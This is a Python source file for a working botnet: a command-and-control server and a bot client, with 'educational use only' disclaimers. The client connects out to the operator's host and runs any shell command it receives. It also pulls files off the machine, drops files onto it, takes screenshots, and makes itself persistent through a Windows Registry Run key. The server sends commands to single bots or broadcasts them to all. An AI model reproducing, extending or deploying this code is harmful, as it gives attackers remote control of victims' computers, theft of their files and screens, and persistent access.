import socket
import threading
import sys
import argparse
import json
import time
import os
import subprocess
import base64
import platform

class BotnetC2Server:
    """
    A conceptual example of a simple Botnet Command and Control (C2) server.
    This tool demonstrates basic server-client communication, where the server
    can send commands to connected 'bots' (clients) and receive their output.

    WARNING: This tool is for educational and ethical hacking purposes ONLY.
    Unauthorized use of botnets is illegal and harmful. Do not deploy or use
    this code on any system without explicit permission. The developer is not
    responsible for any misuse or damage caused by this software.
    """

    def __init__(self, host='0.0.0.0', port=8080):
        self.host = host
        self.port = port
        self.clients = {}
        self.client_counter = 0
        self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.lock = threading.Lock()

    def _handle_client(self, client_socket, addr, client_id):
        """
        Handles communication with a single connected client (bot).
        """
        print(f"[+] Bot {client_id} connected from {addr}")
        try:
            while True:
                data = client_socket.recv(4096).decode('utf-8')
                if not data:
                    break
                print(f"[Bot {client_id} Output]: {data}")
        except (socket.error, ConnectionResetError):
            print(f"[-] Bot {client_id} disconnected from {addr}")
        finally:
            with self.lock:
                if client_id in self.clients:
                    del self.clients[client_id]
            client_socket.close()

    def start(self):
        """
        Starts the C2 server, listening for incoming bot connections.
        """
        try:
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            print(f"[*] C2 Server listening on {self.host}:{self.port}")

            threading.Thread(target=self._accept_connections, daemon=True).start()
            self._command_loop()

        except Exception as e:
            print(f"[-] Error starting C2 server: {e}")
        finally:
            self.server_socket.close()

    def _accept_connections(self):
        """
        Accepts incoming client connections.
        """
        while True:
            try:
                client_socket, addr = self.server_socket.accept()
                with self.lock:
                    self.client_counter += 1
                    client_id = self.client_counter
                    self.clients[client_id] = client_socket
                threading.Thread(target=self._handle_client, args=(client_socket, addr, client_id), daemon=True).start()
            except socket.error:
                break # Server socket closed

    def _command_loop(self):
        """
        Allows the operator to send commands to connected bots.
        """
        while True:
            command_line = input("C2> ")
            parts = command_line.split(' ', 1)
            command = parts[0].lower()
            args = parts[1] if len(parts) > 1 else ""

            if command == 'exit':
                print("[*] Shutting down C2 server.")
                with self.lock:
                    for client_id, client_socket in list(self.clients.items()):
                        try:
                            client_socket.sendall(b'exit') # Send exit command to bots
                            client_socket.close()
                        except socket.error:
                            pass
                self.server_socket.close()
                break
            elif command == 'list':
                with self.lock:
                    if self.clients:
                        print("[+] Connected Bots:")
                        for client_id in self.clients:
                            print(f"  - Bot ID: {client_id}")
                    else:
                        print("[-] No bots connected.")
            elif command == 'send':
                send_parts = args.split(' ', 1)
                if len(send_parts) == 2:
                    try:
                        target_id = int(send_parts[0])
                        cmd_to_send = send_parts[1]
                        with self.lock:
                            if target_id in self.clients:
                                self.clients[target_id].sendall(cmd_to_send.encode('utf-8'))
                                print(f"[+] Command '{cmd_to_send}' sent to Bot {target_id}")
                            else:
                                print(f"[-] Bot {target_id} not found.")
                    except ValueError:
                        print("[-] Invalid bot ID. Usage: send <bot_id> <command>")
                else:
                    print("[-] Usage: send <bot_id> <command>")
            elif command == 'broadcast':
                cmd_to_send = args
                with self.lock:
                    if self.clients:
                        print(f"[+] Broadcasting command '{cmd_to_send}' to all bots.")
                        for client_id, client_socket in list(self.clients.items()):
                            try:
                                client_socket.sendall(cmd_to_send.encode('utf-8'))
                            except socket.error:
                                print(f"[-] Failed to send to Bot {client_id} (disconnected).")
                                del self.clients[client_id]
                    else:
                        print("[-] No bots connected to broadcast to.")
            elif command == 'topology':
                print("\n--- Botnet Topology (Conceptual) ---")
                with self.lock:
                    if self.clients:
                        for client_id in self.clients:
                            print(f"  Bot ID: {client_id}")
                    else:
                        print("  No bots connected to display topology.")
                print("------------------------------------")
            else:
                print("[-] Unknown command. Available commands: list, send <bot_id> <command>, broadcast <command>, topology, exit")

class BotClient:
    """
    A conceptual example of a simple Bot client that connects to a C2 server.
    This client receives commands from the server, executes them, and sends back the output.

    WARNING: This tool is for educational and ethical hacking purposes ONLY.
    Unauthorized use of botnets is illegal and harmful. Do not deploy or use
    this code on any system without explicit permission. The developer is not
    responsible for any misuse or damage caused by this software.
    """

    def __init__(self, c2_host, c2_port):
        self.c2_host = c2_host
        self.c2_port = c2_port
        self.client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    def _execute_command(self, command):
        """
        Executes a command on the bot's system and returns the output.
        In a real scenario, this would execute actual system commands.
        """
        try:
            if command.lower() == 'exit':
                return "Exiting bot..."
            elif command.lower().startswith('echo '):
                return command[len('echo '):]
            elif command.lower().startswith('download '):
                file_path = command[len('download '):].strip()
                if os.path.exists(file_path) and os.path.isfile(file_path):
                    with open(file_path, 'rb') as f:
                        file_content = base64.b64encode(f.read()).decode('utf-8')
                    return f"FILE_CONTENT:{file_path}:{file_content}"
                else:
                    return f"ERROR: File not found or not a file: {file_path}"
            elif command.lower().startswith('upload '):
                parts = command[len('upload '):].split(':', 1)
                if len(parts) == 2:
                    file_path = parts[0].strip()
                    file_content_b64 = parts[1].strip()
                    try:
                        file_content = base64.b64decode(file_content_b64)
                        with open(file_path, 'wb') as f:
                            f.write(file_content)
                        return f"SUCCESS: File {file_path} uploaded."
                    except Exception as e:
                        return f"ERROR: Failed to upload file {file_path}: {e}"
                else:
                    return "ERROR: Usage: upload <filepath>:<base64_content>"
            elif command.lower() == 'screenshot':
                if platform.system() == "Windows":
                    try:
                        # Requires Pillow: pip install Pillow
                        from PIL import ImageGrab
                        screenshot = ImageGrab.grab()
                        screenshot_path = f"screenshot_{int(time.time())}.png"
                        screenshot.save(screenshot_path)
                        with open(screenshot_path, 'rb') as f:
                            img_content = base64.b64encode(f.read()).decode('utf-8')
                        os.remove(screenshot_path) # Clean up
                        return f"SCREENSHOT_CONTENT:{screenshot_path}:{img_content}"
                    except ImportError:
                        return "ERROR: Pillow library not found. Install with 'pip install Pillow'"
                    except Exception as e:
                        return f"ERROR: Failed to take screenshot: {e}"
                else:
                    return "ERROR: Screenshot command only supported on Windows."
            elif command.lower() == 'persist':
                if platform.system() == "Windows":
                    try:
                        # Simple persistence via Registry Run key
                        # This assumes the bot is run as a .py file, which is not ideal for real persistence.
                        # For a real bot, you'd compile to exe and use more sophisticated methods.
                        current_script_path = os.path.abspath(sys.argv[0])
                        reg_command = f'reg add HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v "BotClient" /t REG_SZ /d "pythonw {current_script_path}" /f'
                        subprocess.run(reg_command, shell=True, check=True, capture_output=True)
                        return "SUCCESS: Persistence added via Registry Run key."
                    except Exception as e:
                        return f"ERROR: Failed to add persistence: {e}"
                else:
                    return "ERROR: Persistence command only supported on Windows."
            else:
                # Execute system commands
                result = subprocess.run(command, shell=True, capture_output=True, text=True, errors='ignore')
                return result.stdout + result.stderr
        except Exception as e:
            return f"Error executing command: {e}"

    def start(self):
        """
        Starts the bot client, attempting to connect to the C2 server.
        """
        while True:
            try:
                self.client_socket.connect((self.c2_host, self.c2_port))
                print(f"[+] Connected to C2 server at {self.c2_host}:{self.c2_port}")
                while True:
                    command = self.client_socket.recv(4096).decode('utf-8')
                    if not command:
                        break
                    if command.lower() == 'exit':
                        print("[*] Received exit command from C2. Disconnecting.")
                        break

                    output = self._execute_command(command)
                    self.client_socket.sendall(output.encode('utf-8'))
            except (socket.error, ConnectionRefusedError, ConnectionResetError) as e:
                print(f"[-] Connection to C2 server lost or refused: {e}. Retrying in 5 seconds...")
                self.client_socket.close()
                self.client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM) # Recreate socket
                time.sleep(5)
            except Exception as e:
                print(f"[-] An unexpected error occurred: {e}")
                break
            finally:
                self.client_socket.close()
                if command.lower() == 'exit': # Only exit if explicitly told to
                    break

if __name__ == "__main__":
    # Legal Warning
    print("--------------------------------------------------------------------")
    print("WARNING: This tool is for educational and ethical hacking purposes ONLY.")
    print("Unauthorized use of botnets is illegal and harmful. Do not deploy or use")
    print("this code on any system without explicit permission. The developer is not")
    print("responsible for any misuse or damage caused by this software.")
    print("--------------------------------------------------------------------\n")

    parser = argparse.ArgumentParser(description="Botnet Command and Control (C2) Tool.")
    subparsers = parser.add_subparsers(dest="mode", help="Operation mode: server or client.")

    # Server mode parser
    server_parser = subparsers.add_parser("server", help="Run as C2 server.")
    server_parser.add_argument("--host", default="0.0.0.0", help="Host address to listen on (default: 0.0.0.0).")
    server_parser.add_argument("--port", type=int, default=8080, help="Port to listen on (default: 8080).")

    # Client mode parser
    client_parser = subparsers.add_parser("client", help="Run as bot client.")
    client_parser.add_argument("--c2_host", required=True, help="C2 server host address.")
    client_parser.add_argument("--c2_port", type=int, required=True, help="C2 server port.")

    args = parser.parse_args()

    if args.mode == "server":
        c2_server = BotnetC2Server(args.host, args.port)
        c2_server.start()
    elif args.mode == "client":
        bot_client = BotClient(args.c2_host, args.c2_port)
        bot_client.start()
    else:
        parser.print_help()